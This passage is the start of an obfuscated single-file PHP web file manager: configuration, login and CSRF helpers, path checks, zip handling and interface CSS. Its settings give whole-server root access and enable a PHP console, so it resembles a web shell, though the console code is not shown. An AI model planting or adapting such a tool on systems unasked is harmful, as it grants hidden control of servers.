<?php
define('FM_PASSWORD', "\$2y\$10\$ug3jhUybBVisigisCy1ti.sMlnQHbdCpz0ndEUbDSpo/wzLvROj6i");
define("FM_ROOT", "/");
define("FM_TITLE", 'File Manager');
define('FM_TIMEZONE', "UTC");
define("FM_IDLE_MINUTES", 0);
define("FM_MAX_EDIT_MB", 4);
define('FM_ALLOW_PHP_CONSOLE', true);
define("FM_CHUNK_CHARS", 3000);
define("FM_CHUNK_DELAY_MS", 50);
$GLOBALS["FM_IP_ALLOWLIST"] = array();
$GLOBALS['FM_HIDDEN'] = array('.git', '.env', ".htpasswd", ".ssh");
if (!function_exists('hash_equals')) {
function hash_equals($_a97c9c, $_e9b824) {
$_a97c9c = (string)$_a97c9c; $_e9b824 = (string)$_e9b824;
if (strlen($_a97c9c) !== strlen($_e9b824)) { return false; }
$_59b5d4 = 0;
for ($_54f2fe = 0, $_76ff7c = strlen($_a97c9c); $_54f2fe < $_76ff7c; $_54f2fe++) {
$_59b5d4 |= ord($_a97c9c[$_54f2fe]) ^ ord($_e9b824[$_54f2fe]);
}
return $_59b5d4 === 0;
}
}
if (!function_exists("random_bytes")) {
function random_bytes($_5c85ca) {
$_5c85ca = (int)$_5c85ca;
if (function_exists("openssl_random_pseudo_bytes")) {
$_351664 = false;
$_d8cb1f = openssl_random_pseudo_bytes($_5c85ca, $_351664);
if ($_d8cb1f !== false && $_351664) { return $_d8cb1f; }
}
if (function_exists('mcrypt_create_iv') && defined("MCRYPT_DEV_URANDOM")) {
$_d8cb1f = mcrypt_create_iv($_5c85ca, MCRYPT_DEV_URANDOM);
if ($_d8cb1f !== false) { return $_d8cb1f; }
}
$_b6d98c = @fopen("/dev/urandom", 'rb');
if ($_b6d98c) { $_d8cb1f = fread($_b6d98c, $_5c85ca); fclose($_b6d98c); if ($_d8cb1f !== false && strlen($_d8cb1f) === $_5c85ca) { return $_d8cb1f; } }
$_d8cb1f = "";
for ($_54f2fe = 0; $_54f2fe < $_5c85ca; $_54f2fe++) { $_d8cb1f .= chr(mt_rand(0, 255)); }
return $_d8cb1f;
}
}
if (!defined("PASSWORD_DEFAULT")) { define("PASSWORD_DEFAULT", 1); }
if (!function_exists('password_hash')) {
function password_hash($_4293ba, $_430c01 = PASSWORD_DEFAULT, $_2fd2bf = array()) {
$_8e90fb = isset($_2fd2bf['cost']) ? (int)$_2fd2bf['cost'] : 10;
if ($_8e90fb < 4 || $_8e90fb > 31) { $_8e90fb = 10; }
$_cf5b5c = '';
$_f17287 = random_bytes(16);
$_db802c = "./ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
for ($_54f2fe = 0; $_54f2fe < 22; $_54f2fe++) { $_cf5b5c .= $_db802c[ord($_f17287[$_54f2fe % 16]) % 64]; }
$_02513b = crypt($_4293ba, sprintf('$2y$%02d$', $_8e90fb) . $_cf5b5c);
return (is_string($_02513b) && strlen($_02513b) === 60) ? $_02513b : false;
}
}
if (!function_exists("password_verify")) {
function password_verify($_4293ba, $_02513b) {
if (!is_string($_02513b) || strlen($_02513b) < 13) { return false; }
$_746ee0 = crypt($_4293ba, $_02513b);
return is_string($_746ee0) && hash_equals($_746ee0, $_02513b);
}
}
@date_default_timezone_set(FM_TIMEZONE);
if (function_exists('mb_internal_encoding')) { mb_internal_encoding("UTF-8"); }
error_reporting(E_ALL & ~E_DEPRECATED & ~E_NOTICE);
@header("X-Content-Type-Options: nosniff");
@header('X-Frame-Options: DENY');
@header('Referrer-Policy: no-referrer');
@header("Cache-Control: no-store, no-cache, must-revalidate");
function _f9e5e911b($_0a7bad, $_f2b27c = "") { return isset($_GET[$_0a7bad]) ? $_GET[$_0a7bad] : $_f2b27c; }
function _f93153570($_0a7bad, $_f2b27c = "") { return isset($_POST[$_0a7bad]) ? $_POST[$_0a7bad] : $_f2b27c; }
function _f2144185b($_0a7bad, $_f2b27c = "") { return isset($_SERVER[$_0a7bad]) ? $_SERVER[$_0a7bad] : $_f2b27c; }
function _ff89c2880($_d238b0) {
return htmlspecialchars((string)$_d238b0, ENT_QUOTES, 'UTF-8');
}
function _f28fa10f5() {
static $_59b5d4 = null;
if ($_59b5d4 === null) {
$_60b998 = realpath(FM_ROOT);
$_59b5d4 = rtrim(str_replace('\\', '/', $_60b998 !== false ? $_60b998 : dirname(__FILE__)), '/');
}
return $_59b5d4;
}
function _ffbcdad95() {
return basename(_f2144185b("SCRIPT_NAME", "filemanager.php"));
}
function _f0e1cd9e6() {
return (string)_f2144185b("REMOTE_ADDR", "0.0.0.0");
}
function _fde237f7b($_c0fb3a) {
$_c0fb3a = str_replace('\\', "/", $_c0fb3a);
foreach (explode('/', $_c0fb3a) as $_32a310) {
if ($_32a310 !== '' && in_array($_32a310, $GLOBALS['FM_HIDDEN'], true)) { return true; }
}
return false;
}
function _f13f05ccf($_c0fb3a) {
$_c0fb3a = str_replace('\\', '/', $_c0fb3a);
$_c0fb3a = preg_replace('#/+#', '/', $_c0fb3a);
$_c0fb3a = trim((string)$_c0fb3a, '/');
if ($_c0fb3a !== "" && _fde237f7b($_c0fb3a)) { return null; }
$_8a9fae = _f28fa10f5();
$_60b998 = realpath($_8a9fae . "/" . $_c0fb3a);
if ($_60b998 === false) { return null; }
$_60b998 = rtrim(str_replace("\\", "/", $_60b998), '/');
if ($_60b998 === "") { $_60b998 = '/'; }
if ($_60b998 !== $_8a9fae && strpos($_60b998, $_8a9fae . '/') !== 0) { return null; }
return $_60b998;
}
function _f2a2f0d5f($_cbd850) {
$_cbd850 = rtrim(str_replace('\\', '/', $_cbd850), '/');
if ($_cbd850 === _f28fa10f5()) { return ""; }
return ltrim(substr($_cbd850, strlen(_f28fa10f5())), "/");
}
function _f35df4276() {
$_8914cb = realpath(dirname(__FILE__));
if ($_8914cb === false) { return ""; }
return _f2a2f0d5f(rtrim(str_replace('\\', '/', $_8914cb), "/"));
}
function _f4c54c04e($_0cd6ab, $_29e5d6) {
$_29e5d6 = trim(str_replace('\\', "/", $_29e5d6));
$_29e5d6 = basename($_29e5d6);
if ($_29e5d6 === '' || $_29e5d6 === '.' || $_29e5d6 === "..") { return null; }
if (strpbrk($_29e5d6, "\x00\r\n") !== false) { return null; }
if (in_array($_29e5d6, $GLOBALS["FM_HIDDEN"], true)) { return null; }
$_8914cb = _f13f05ccf($_0cd6ab);
if ($_8914cb === null || !is_dir($_8914cb)) { return null; }
return ($_8914cb === '/' ? '/' . $_29e5d6 : $_8914cb . "/" . $_29e5d6);
}
function _ffde844c0($_cbd850) {
$_069635 = realpath(__FILE__);
return $_069635 !== false && str_replace('\\', "/", $_069635) === str_replace('\\', '/', $_cbd850);
}
function _fde0aabad($_76ff7c) {
$_76ff7c = (float)$_76ff7c;
$_2e135b = array('B', "KB", "MB", "GB", 'TB');
$_54f2fe = 0;
while ($_76ff7c >= 1024 && $_54f2fe < count($_2e135b) - 1) { $_76ff7c /= 1024; $_54f2fe++; }
return ($_54f2fe === 0 ? (string)(int)$_76ff7c : number_format($_76ff7c, $_76ff7c < 10 ? 1 : 0)) . ' ' . $_2e135b[$_54f2fe];
}
function _fc63a1f9b($_cbd850) {
$_0ffb57 = @fileperms($_cbd850);
return $_0ffb57 === false ? "???" : substr(decoct($_0ffb57), -3);
}
function _f01ff6c8b($_0c98d8) {
if (is_link($_0c98d8) || (!is_dir($_0c98d8) && file_exists($_0c98d8))) { return @unlink($_0c98d8); }
if (!is_dir($_0c98d8)) { return false; }
$_f79e75 = @scandir($_0c98d8);
if ($_f79e75 === false) { return false; }
foreach ($_f79e75 as $_54f2fe) {
if ($_54f2fe === '.' || $_54f2fe === "..") { continue; }
if (!_f01ff6c8b($_0c98d8 . '/' . $_54f2fe)) { return false; }
}
return @rmdir($_0c98d8);
}
function _f29fef5a3($_0c98d8, $_4a02c1) {
$_d2aa4c = @chmod($_0c98d8, $_4a02c1);
if (is_dir($_0c98d8) && !is_link($_0c98d8)) {
$_f79e75 = @scandir($_0c98d8);
if ($_f79e75 !== false) {
foreach ($_f79e75 as $_54f2fe) {
if ($_54f2fe === "." || $_54f2fe === "..") { continue; }
$_d2aa4c = _f29fef5a3($_0c98d8 . "/" . $_54f2fe, $_4a02c1) && $_d2aa4c;
}
}
}
return $_d2aa4c;
}
function _f0b49081b($_cbd850, $_c0fb3a, $_031a15, &$_95c3b6) {
if ($_cbd850 === '') { $_cbd850 = _f28fa10f5(); }
if ($_cbd850 === "") { $_cbd850 = '/'; }
if ($_031a15 > 4 || count($_95c3b6) > 300) { return; }
$_f79e75 = @scandir($_cbd850);
if ($_f79e75 === false) { return; }
sort($_f79e75, SORT_NATURAL | SORT_FLAG_CASE);
foreach ($_f79e75 as $_54f2fe) {
if ($_54f2fe === '.' || $_54f2fe === ".." || $_54f2fe[0] === ".") { continue; }
if (in_array($_54f2fe, $GLOBALS['FM_HIDDEN'], true)) { continue; }
$_05e43c = ($_cbd850 === "/" ? "/" . $_54f2fe : $_cbd850 . "/" . $_54f2fe);
if (!is_dir($_05e43c) || is_link($_05e43c)) { continue; }
$_38f3b2 = ($_c0fb3a === "" ? $_54f2fe : $_c0fb3a . '/' . $_54f2fe);
$_95c3b6[] = $_38f3b2;
_f0b49081b($_05e43c, $_38f3b2, $_031a15 + 1, $_95c3b6);
}
}
function _f46e4a436() { return class_exists('ZipArchive'); }
function _f8ed77abf($_cbd850, $_c0fb3a, $_c1f3e0) {
$_27f397 = is_dir($_cbd850);
return array(
"name" => basename($_cbd850),
"label" => $_c1f3e0,
'rel' => $_c0fb3a,
"abs" => $_cbd850,
'dir' => $_27f397,
'link' => is_link($_cbd850),
"size" => $_27f397 ? 0 : (int)@filesize($_cbd850),
'mtime' => (int)@filemtime($_cbd850),
"perms" => _fc63a1f9b($_cbd850),
"write" => is_writable($_cbd850),
);
}
function _f5bc10386($_d64b90, $_0cd6ab, $_96b9c7, &$_95c3b6, $_031a15) {
if ($_031a15 > 12 || count($_95c3b6) > 2000) { return; }
$_f79e75 = @scandir($_d64b90);
if ($_f79e75 === false) { return; }
foreach ($_f79e75 as $_54f2fe) {
if ($_54f2fe === "." || $_54f2fe === "..") { continue; }
if (in_array($_54f2fe, $GLOBALS["FM_HIDDEN"], true)) { continue; }
$_cbd850 = ($_d64b90 === '/' ? '/' . $_54f2fe : $_d64b90 . '/' . $_54f2fe);
$_c0fb3a = ($_0cd6ab === '' ? $_54f2fe : $_0cd6ab . "/" . $_54f2fe);
if (strpos(strtolower($_54f2fe), $_96b9c7) !== false) {
$_95c3b6[] = $_c0fb3a;
if (count($_95c3b6) > 2000) { return; }
}
if (is_dir($_cbd850) && !is_link($_cbd850)) { _f5bc10386($_cbd850, $_c0fb3a, $_96b9c7, $_95c3b6, $_031a15 + 1); }
}
}
function _f22c865c6($_ad1a61, $_cbd850, $_5e11c7) {
if (is_link($_cbd850)) { return; }
if (is_file($_cbd850)) { $_ad1a61->addFile($_cbd850, $_5e11c7); return; }
if (!is_dir($_cbd850)) { return; }
$_ad1a61->addEmptyDir($_5e11c7);
$_f79e75 = @scandir($_cbd850);
if ($_f79e75 === false) { return; }
foreach ($_f79e75 as $_54f2fe) {
if ($_54f2fe === "." || $_54f2fe === "..") { continue; }
if (in_array($_54f2fe, $GLOBALS['FM_HIDDEN'], true)) { continue; }
_f22c865c6($_ad1a61, $_cbd850 . "/" . $_54f2fe, $_5e11c7 . "/" . $_54f2fe);
}
}
function _f4f41fb3b($_5e0bec, $_b4b759, $_59cf5a) {
if (!_f46e4a436()) { return false; }
$_3558d0 = tempnam(sys_get_temp_dir(), 'fmzip');
if ($_3558d0 === false) { return false; }
$_ad1a61 = new ZipArchive();
if ($_ad1a61->open($_3558d0, ZipArchive::OVERWRITE) !== true) { @unlink($_3558d0); return false; }
$_b4b759 = rtrim(str_replace('\\', '/', $_b4b759), "/");
foreach ($_5e0bec as $_cbd850) {
$_b2a1ec = str_replace("\\", '/', $_cbd850);
$_5e11c7 = ($_b4b759 !== "" && strpos($_b2a1ec, $_b4b759 . '/') === 0)
? substr($_b2a1ec, strlen($_b4b759) + 1) : basename($_b2a1ec);
_f22c865c6($_ad1a61, $_cbd850, $_5e11c7);
}
$_ad1a61->close();
while (ob_get_level() > 0) { ob_end_clean(); }
header("Content-Type: application/zip");
header("Content-Length: " . filesize($_3558d0));
header("Content-Disposition: attachment; filename=\"" . str_replace('"', '', $_59cf5a) . "\"");
header('X-Content-Type-Options: nosniff');
$_b6d98c = fopen($_3558d0, 'rb');
if ($_b6d98c) { fpassthru($_b6d98c); fclose($_b6d98c); }
@unlink($_3558d0);
exit;
}
function _fb5b29a00($_9b05c5, $_a1256e) {
if (!_f46e4a436()) { return false; }
$_ad1a61 = new ZipArchive();
if ($_ad1a61->open($_9b05c5) !== true) { return false; }
if (!@mkdir($_a1256e, 0755) && !is_dir($_a1256e)) { $_ad1a61->close(); return false; }
$_857753 = realpath($_a1256e);
if ($_857753 === false) { $_ad1a61->close(); return false; }
$_857753 = rtrim(str_replace('\\', "/", $_857753), '/');
$_744c55 = 0;
for ($_54f2fe = 0; $_54f2fe < $_ad1a61->numFiles; $_54f2fe++) {
$_29e5d6 = $_ad1a61->getNameIndex($_54f2fe);
if ($_29e5d6 === false) { continue; }
$_29e5d6 = str_replace('\\', "/", $_29e5d6);
if ($_29e5d6 === "" || $_29e5d6[0] === "/" || strpos($_29e5d6, "../") !== false) { continue; }
$_964cee = $_857753 . '/' . $_29e5d6;
if (substr($_29e5d6, -1) === "/") { @mkdir($_964cee, 0755, true); continue; }
$_8914cb = dirname($_964cee);
if (!is_dir($_8914cb)) { @mkdir($_8914cb, 0755, true); }
$_f388d2 = realpath($_8914cb);
if ($_f388d2 === false) { continue; }
$_f388d2 = str_replace('\\', '/', $_f388d2);
if ($_f388d2 !== $_857753 && strpos($_f388d2 . "/", $_857753 . "/") !== 0) { continue; }
$_0b5577 = $_ad1a61->getStream($_29e5d6);
if (!$_0b5577) { continue; }
$_e54117 = @fopen($_964cee, "wb");
if ($_e54117) {
stream_copy_to_stream($_0b5577, $_e54117);
fclose($_e54117);
@chmod($_964cee, 0644);
$_744c55++;
}
fclose($_0b5577);
}
$_ad1a61->close();
return $_744c55;
}
function _f23790865($_cbd850) {
$_93b73a = array(
'png' => 'image/png', "jpg" => 'image/jpeg', "jpeg" => "image/jpeg",
'gif' => "image/gif", 'webp' => 'image/webp', 'avif' => "image/avif",
'bmp' => 'image/bmp', 'ico' => "image/x-icon", 'svg' => 'image/svg+xml',
'pdf' => 'application/pdf',
);
$_4dd8b5 = strtolower(pathinfo($_cbd850, PATHINFO_EXTENSION));
return isset($_93b73a[$_4dd8b5]) ? $_93b73a[$_4dd8b5] : 'application/octet-stream';
}
function _f347e347e($_cbd850) {
return in_array(strtolower(pathinfo($_cbd850, PATHINFO_EXTENSION)),
array("png", 'jpg', "jpeg", "gif", "webp", "avif", "bmp", 'ico', 'svg'), true);
}
function _f7673598c($_cbd850) {
$_4dd8b5 = strtolower(pathinfo($_cbd850, PATHINFO_EXTENSION));
$_be17c9 = array("php",'phtml','php5','html','htm','css','js','mjs',"json","txt","md",
"xml","svg",'csv',"ini","conf",'yml',"yaml",'log','sql','sh','htaccess',
"env","tpl",'twig',"jsx",'ts','tsx',"scss","less");
if (in_array($_4dd8b5, $_be17c9, true) || $_4dd8b5 === '') { return true; }
$_b6d98c = @fopen($_cbd850, 'rb');
if (!$_b6d98c) { return false; }
$_72615a = (string)fread($_b6d98c, 4096);
fclose($_b6d98c);
return $_72615a === '' || strpos($_72615a, "\x00") === false;
}
function _facb1b06c($_cbd850) {
static $_b62995 = false;
if ($_b62995 === false) {
$_59b5d4 = realpath(_f2144185b('DOCUMENT_ROOT', ''));
$_b62995 = $_59b5d4 === false ? '' : rtrim(str_replace('\\', "/", $_59b5d4), "/");
}
if ($_b62995 === "") { return null; }
$_cbd850 = str_replace("\\", '/', $_cbd850);
if (strpos($_cbd850, $_b62995 . "/") !== 0) { return null; }
$_f8f663 = array_map('rawurlencode', explode("/", substr($_cbd850, strlen($_b62995))));
return implode('/', $_f8f663);
}
function fm_flash($_20c237, $_7d0d47) {
if (!isset($_SESSION["fm_flash"])) { $_SESSION["fm_flash"] = array(); }
$_SESSION['fm_flash'][] = array("t" => $_20c237, "m" => $_7d0d47);
}
function _fad4900ce() {
$_132cd3 = isset($_SESSION["fm_flash"]) ? $_SESSION['fm_flash'] : array();
unset($_SESSION["fm_flash"]);
return $_132cd3;
}
function _fdf1b8e05($_7be18f = array()) {
$_93f644 = http_build_query($_7be18f);
return _ffbcdad95() . ($_93f644 === '' ? '' : '?' . $_93f644);
}
function _f43cefe41($_7be18f = array()) {
header('Location: ' . _fdf1b8e05($_7be18f), true, 303);
exit;
}
function _f4372e9c6() {
return FM_PASSWORD === 'CHANGE_ME' || FM_PASSWORD === '';
}
function _f7e02706b($_239567) {
$_80376f = FM_PASSWORD;
if (strlen($_80376f) > 3 && $_80376f[0] === "\$") {
return password_verify($_239567, $_80376f);
}
return hash_equals($_80376f, (string)$_239567);
}
function _f6f362efc() {
$_3558d0 = sys_get_temp_dir();
if ($_3558d0 === '' || !is_writable($_3558d0)) { return null; }
return $_3558d0 . '/fm_login_' . md5(_f0e1cd9e6() . '|' . __FILE__) . '.json';
}
function _f3699239a() {
$_132cd3 = _f6f362efc();
if ($_132cd3 === null || !is_file($_132cd3)) { return array('fails' => 0, 'until' => 0); }
$_f2b27c = json_decode((string)@file_get_contents($_132cd3), true);
if (!is_array($_f2b27c)) { return array("fails" => 0, "until" => 0); }
return array(
'fails' => isset($_f2b27c['fails']) ? (int)$_f2b27c["fails"] : 0,
'until' => isset($_f2b27c['until']) ? (int)$_f2b27c['until'] : 0,
);
}
function _f2895304e($_e50ac7) {
$_132cd3 = _f6f362efc();
if ($_132cd3 === null) { return; }
if (!$_e50ac7) { @unlink($_132cd3); return; }
$_d238b0 = _f3699239a();
$_d238b0['fails'] += 1;
$_d238b0["until"] = $_d238b0['fails'] >= 5 ? time() + 600 : 0;
@file_put_contents($_132cd3, json_encode($_d238b0), LOCK_EX);
}
function _fb0f62842() {
$_d238b0 = _f3699239a();
return max(0, $_d238b0['until'] - time());
}
function _fce3d144a($_de436f, $_f74114) {
$_7bf603 = isset($GLOBALS["FM_COOKIE"]) ? $GLOBALS['FM_COOKIE']
: array('path' => '/', 'secure' => false, "life" => 0);
if (PHP_VERSION_ID >= 70300) {
setcookie("FMAUTH", $_de436f, array(
"expires" => $_f74114, "path" => $_7bf603['path'], "domain" => "",
"secure" => $_7bf603['secure'], "httponly" => true, "samesite" => 'Lax',
));
} else {
setcookie('FMAUTH', $_de436f, $_f74114, $_7bf603["path"] . '; samesite=Lax', '', $_7bf603['secure'], true);
}
}
function _f158c424e() {
if (empty($_SESSION["fm_auth"]) || empty($_SESSION["fm_tok"])) { return false; }
$_1ac0c9 = isset($_COOKIE["FMAUTH"]) ? (string)$_COOKIE['FMAUTH'] : "";
if ($_1ac0c9 === "" || !hash_equals($_SESSION["fm_tok"], $_1ac0c9)) { return false; }
if (FM_IDLE_MINUTES > 0) {
$_93d64d = isset($_SESSION["fm_seen"]) ? (int)$_SESSION["fm_seen"] : 0;
if (time() - $_93d64d > FM_IDLE_MINUTES * 60) { return false; }
}
return true;
}
function _f702be5b9() {
session_regenerate_id(true);
$_SESSION["fm_auth"] = true;
$_SESSION['fm_tok'] = bin2hex(random_bytes(32));
$_SESSION['fm_seen'] = time();
$_SESSION['fm_csrf'] = bin2hex(random_bytes(16));
$_08267b = isset($GLOBALS["FM_COOKIE"]['life']) ? (int)$GLOBALS["FM_COOKIE"]['life'] : 0;
_fce3d144a($_SESSION["fm_tok"], $_08267b > 0 ? time() + $_08267b : 0);
}
function _f2c6eb98d() {
$_SESSION = array();
if (ini_get("session.use_cookies")) {
$_0ffb57 = session_get_cookie_params();
setcookie(session_name(), '', time() - 42000, $_0ffb57["path"], $_0ffb57["domain"], $_0ffb57["secure"], $_0ffb57['httponly']);
}
_fce3d144a("", time() - 42000);
session_destroy();
}
function fm_csrf() {
if (empty($_SESSION['fm_csrf'])) { $_SESSION['fm_csrf'] = bin2hex(random_bytes(16)); }
return $_SESSION['fm_csrf'];
}
function _fd9e9a502() {
return "<input type=\"hidden\" name=\"csrf\" value=\"" . _ff89c2880(fm_csrf()) . "\">";
}
function _f8e4fc1c9() {
$_57a869 = (string)_f93153570("csrf", "");
$_d238b0 = isset($_SESSION['fm_csrf']) ? $_SESSION["fm_csrf"] : '';
if ($_57a869 === '' || !hash_equals($_d238b0, $_57a869)) {
http_response_code(400);
exit('Security token expired. Go back, reload the page and try again.');
}
}
if (!function_exists('http_response_code')) {
function http_response_code($_7d3f89) { header("X-Status: " . (int)$_7d3f89, true, (int)$_7d3f89); }
}
$_605671 = (_f2144185b("HTTPS", "off") !== 'off' && _f2144185b("HTTPS", '') !== "")
|| (_f2144185b('HTTP_X_FORWARDED_PROTO', "") === "https")
|| ((int)_f2144185b('SERVER_PORT', 0) === 443);
session_name('FMSESSID');
$_e2bc53 = rtrim(str_replace("\\", "/", dirname((string)_f2144185b('SCRIPT_NAME', "/"))), "/") . "/";
$_5cd330 = FM_IDLE_MINUTES > 0 ? 0 : 2592000;
if ($_5cd330 > 0) {
@ini_set('session.gc_maxlifetime', (string)$_5cd330);
@ini_set('session.cookie_lifetime', (string)$_5cd330);
}
if (PHP_VERSION_ID >= 70300) {
session_set_cookie_params(array(
'lifetime' => $_5cd330, 'path' => $_e2bc53, 'domain' => "",
'secure' => $_605671, 'httponly' => true, "samesite" => "Lax",
));
} else {
session_set_cookie_params($_5cd330, $_e2bc53 . '; samesite=Lax', '', $_605671, true);
}
$GLOBALS['FM_COOKIE'] = array('path' => $_e2bc53, 'secure' => $_605671, 'life' => $_5cd330);
session_start();
if (!empty($GLOBALS["FM_IP_ALLOWLIST"]) && !in_array(_f0e1cd9e6(), $GLOBALS["FM_IP_ALLOWLIST"], true)) {
http_response_code(403);
exit('Access denied for your IP address (' . _ff89c2880(_f0e1cd9e6()) . ").");
}
function _f11c21de3() {
return <<<'CSS'
*,*::before,*::after{box-sizing:border-box}
:root{
  --bg:#f4f5f7;--card:#fff;--line:#e2e5ea;--fg:#1f2328;--mut:#6b7280;
  --acc:#2563eb;--acc-fg:#fff;--danger:#dc2626;--ok:#15803d;--warn:#b45309;
  --hover:#f0f4ff;--r:8px;
}
@media (prefers-color-scheme:dark){
 :root{--bg:#15171c;--card:#1c1f26;--line:#2c3140;--fg:#e6e8ec;--mut:#9aa3b2;
       --acc:#4f8cff;--hover:#232838;--danger:#f87171;--ok:#4ade80;--warn:#fbbf24}
}
html,body{margin:0;padding:0}
body{background:var(--bg);color:var(--fg);font:14px/1.5 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif}
a{color:var(--acc);text-decoration:none}
a:hover{text-decoration:underline}
.wrap{max-width:1180px;margin:0 auto;padding:18px 16px 70px}
.card{background:var(--card);border:1px solid var(--line);border-radius:var(--r)}
h1,h2,h3{margin:0 0 12px;font-weight:600}
h1{font-size:19px}
code,pre,textarea.code,input.mono{font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,"Liberation Mono",monospace}
.top{display:flex;align-items:center;gap:12px;flex-wrap:wrap;margin-bottom:14px}
.brand{font-weight:600;font-size:16px;display:flex;align-items:center;gap:8px}
.brand .dot{width:9px;height:9px;border-radius:50%;background:var(--ok)}
.spacer{flex:1}
.who{color:var(--mut);font-size:12.5px}
.btn{display:inline-flex;align-items:center;gap:6px;padding:7px 12px;border:1px solid var(--line);
     background:var(--card);color:var(--fg);border-radius:6px;cursor:pointer;font-size:13.5px;line-height:1.2}
.btn:hover{background:var(--hover);text-decoration:none}
.btn.primary{background:var(--acc);border-color:var(--acc);color:var(--acc-fg)}
.btn.primary:hover{filter:brightness(1.07)}
.btn.danger{color:var(--danger)}
.btn.danger:hover{background:var(--danger);color:#fff;border-color:var(--danger)}
.btn.sm{padding:4px 9px;font-size:12.5px}
.btn[disabled]{opacity:.5;cursor:not-allowed}
input[type=text],input[type=password],input[type=number],input[type=datetime-local],select,textarea{
  width:100%;padding:8px 10px;border:1px solid var(--line);border-radius:6px;
  background:var(--card);color:var(--fg);font-size:14px}
input:focus,select:focus,textarea:focus{outline:2px solid var(--acc);outline-offset:-1px}
label.f{display:block;margin:10px 0 4px;font-size:12.5px;color:var(--mut);font-weight:500}
.row{display:flex;gap:8px;flex-wrap:wrap;align-items:center}
.chk{display:flex;align-items:center;gap:7px;font-size:13px;margin-top:10px}
.chk input{width:auto}
.bar{display:flex;gap:8px;flex-wrap:wrap;align-items:center;padding:10px 12px;border-bottom:1px solid var(--line)}
.crumbs{display:flex;flex-wrap:wrap;align-items:center;gap:4px;padding:10px 12px;border-bottom:1px solid var(--line);font-size:13.5px}
.crumbs .sep{color:var(--mut)}
.crumbs .cur{color:var(--mut)}
.filter{margin-left:auto;max-width:200px}
.searchform{display:flex;gap:6px;align-items:center}
.searchform input{max-width:190px}
table{width:100%;border-collapse:collapse}
th,td{padding:8px 10px;text-align:left;border-bottom:1px solid var(--line);vertical-align:middle}
th{font-size:12px;text-transform:uppercase;letter-spacing:.03em;color:var(--mut);font-weight:600;white-space:nowrap}
th a{color:inherit}
tbody tr:hover{background:var(--hover)}
td.c1{width:34px}td.c1 input{width:auto}
td.nm{word-break:break-all}
.ico{display:inline-block;width:19px;text-align:center;margin-right:6px;opacity:.85}
.sz,.dt,.pm{white-space:nowrap;color:var(--mut);font-size:13px}
.pm{font-family:ui-monospace,Menlo,Consolas,monospace}
.pm button{background:none;border:0;color:var(--mut);cursor:pointer;font:inherit;padding:2px 4px;border-radius:4px}
.pm button:hover{background:var(--line);color:var(--fg)}
.tag{font-size:11px;color:var(--warn);border:1px solid var(--line);border-radius:20px;padding:1px 7px;margin-left:6px}
.ro{color:var(--danger)}
details.menu{position:relative;display:inline-block}
details.menu>summary{list-style:none;cursor:pointer;padding:3px 9px;border:1px solid var(--line);
  border-radius:6px;user-select:none;color:var(--mut)}
details.menu>summary::-webkit-details-marker{display:none}
details.menu>summary:hover{background:var(--hover);color:var(--fg)}
.pop{position:absolute;right:0;top:110%;z-index:30;min-width:176px;background:var(--card);
  border:1px solid var(--line);border-radius:var(--r);box-shadow:0 8px 26px rgba(0,0,0,.16);padding:5px}
.pop button,.pop a{display:block;width:100%;text-align:left;background:none;border:0;color:var(--fg);
  padding:7px 10px;border-radius:5px;cursor:pointer;font:inherit;box-sizing:border-box}
.pop button:hover,.pop a:hover{background:var(--hover);text-decoration:none}
.pop .rm{color:var(--danger)}
.pop hr{border:0;border-top:1px solid var(--line);margin:4px 0}
.selbar{position:sticky;bottom:0;display:none;gap:8px;flex-wrap:wrap;align-items:center;
  padding:10px 12px;background:var(--card);border-top:1px solid var(--line);border-radius:0 0 var(--r) var(--r)}
.selbar.on{display:flex}
.selbar .n{font-weight:600}
.msg{padding:10px 13px;border-radius:var(--r);margin-bottom:12px;border:1px solid var(--line);background:var(--card)}
.msg.ok{border-left:4px solid var(--ok)}
.msg.err{border-left:4px solid var(--danger)}
.msg.info{border-left:4px solid var(--acc)}
.hint{color:var(--mut);font-size:12.5px;margin-top:8px}
.mask{position:fixed;inset:0;background:rgba(15,18,24,.55);display:none;z-index:100;
  align-items:flex-start;justify-content:center;padding:6vh 14px}
.mask.on{display:flex}
.modal{background:var(--card);border:1px solid var(--line);border-radius:12px;width:100%;max-width:480px;
  padding:18px;box-shadow:0 18px 50px rgba(0,0,0,.3)}
.modal h3{font-size:16px}
.modal .path{color:var(--mut);font-size:12.5px;word-break:break-all;margin:-6px 0 10px}
.modal .foot{display:flex;gap:8px;justify-content:flex-end;margin-top:16px}
textarea.code{min-height:62vh;resize:vertical;font-size:13px;line-height:1.55;tab-size:4;white-space:pre;overflow-wrap:normal;overflow-x:auto}
.editor{display:flex;align-items:stretch;border:1px solid var(--line);border-radius:var(--r);overflow:hidden;background:var(--card)}
.editor .gutter{flex:0 0 auto;min-width:2.5em;padding:12px 8px;margin:0;text-align:right;color:var(--mut);
  background:var(--bg);border-right:1px solid var(--line);user-select:none;overflow:hidden;box-sizing:border-box;
  font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;font-size:13px;line-height:1.55;white-space:pre}
.editor textarea.code{border:0;border-radius:0;flex:1 1 auto;width:100%;padding:12px;resize:none}
.editor textarea.code:focus{outline:none}
.editbar{display:flex;gap:8px;align-items:center;flex-wrap:wrap;padding:10px 12px;border-bottom:1px solid var(--line)}
.editbar .fn{font-weight:600;word-break:break-all}
pre.out{background:var(--bg);border:1px solid var(--line);border-radius:var(--r);padding:12px;
  overflow:auto;max-height:52vh;font-size:12.5px;white-space:pre-wrap;word-break:break-word;margin:0}
.pad{padding:14px}
.login{max-width:360px;margin:11vh auto;padding:26px}
.login h1{text-align:center;margin-bottom:4px}
.login p.sub{text-align:center;color:var(--mut);margin:0 0 18px;font-size:13px}
@media(max-width:640px){
  .wrap{padding:12px 10px 60px}
  .sz,.pm,.dt{display:none}
  th.sz,th.pm,th.dt{display:none}
  .filter{max-width:100%;margin-left:0;width:100%;order:9}
  .searchform{width:100%;order:8}
  .searchform input{flex:1 1 auto;max-width:none}
  .bar{gap:6px}
  .bar .btn{flex:1 1 auto;justify-content:center}
  /* 16px inputs stop iOS from auto-zooming when a field gets focus */
  input[type=text],input[type=password],input[type=number],input[type=datetime-local],select,textarea{font-size:16px}
  th,td{padding:10px 8px}
  td.c1{width:40px}
  .btn,.btn.sm{padding:9px 12px}
  details.menu>summary{padding:7px 12px}
  .pop{min-width:190px}
  .modal{max-width:100%;border-radius:12px}
  .mask{padding:4vh 10px;align-items:flex-start}
  .selbar{gap:6px}
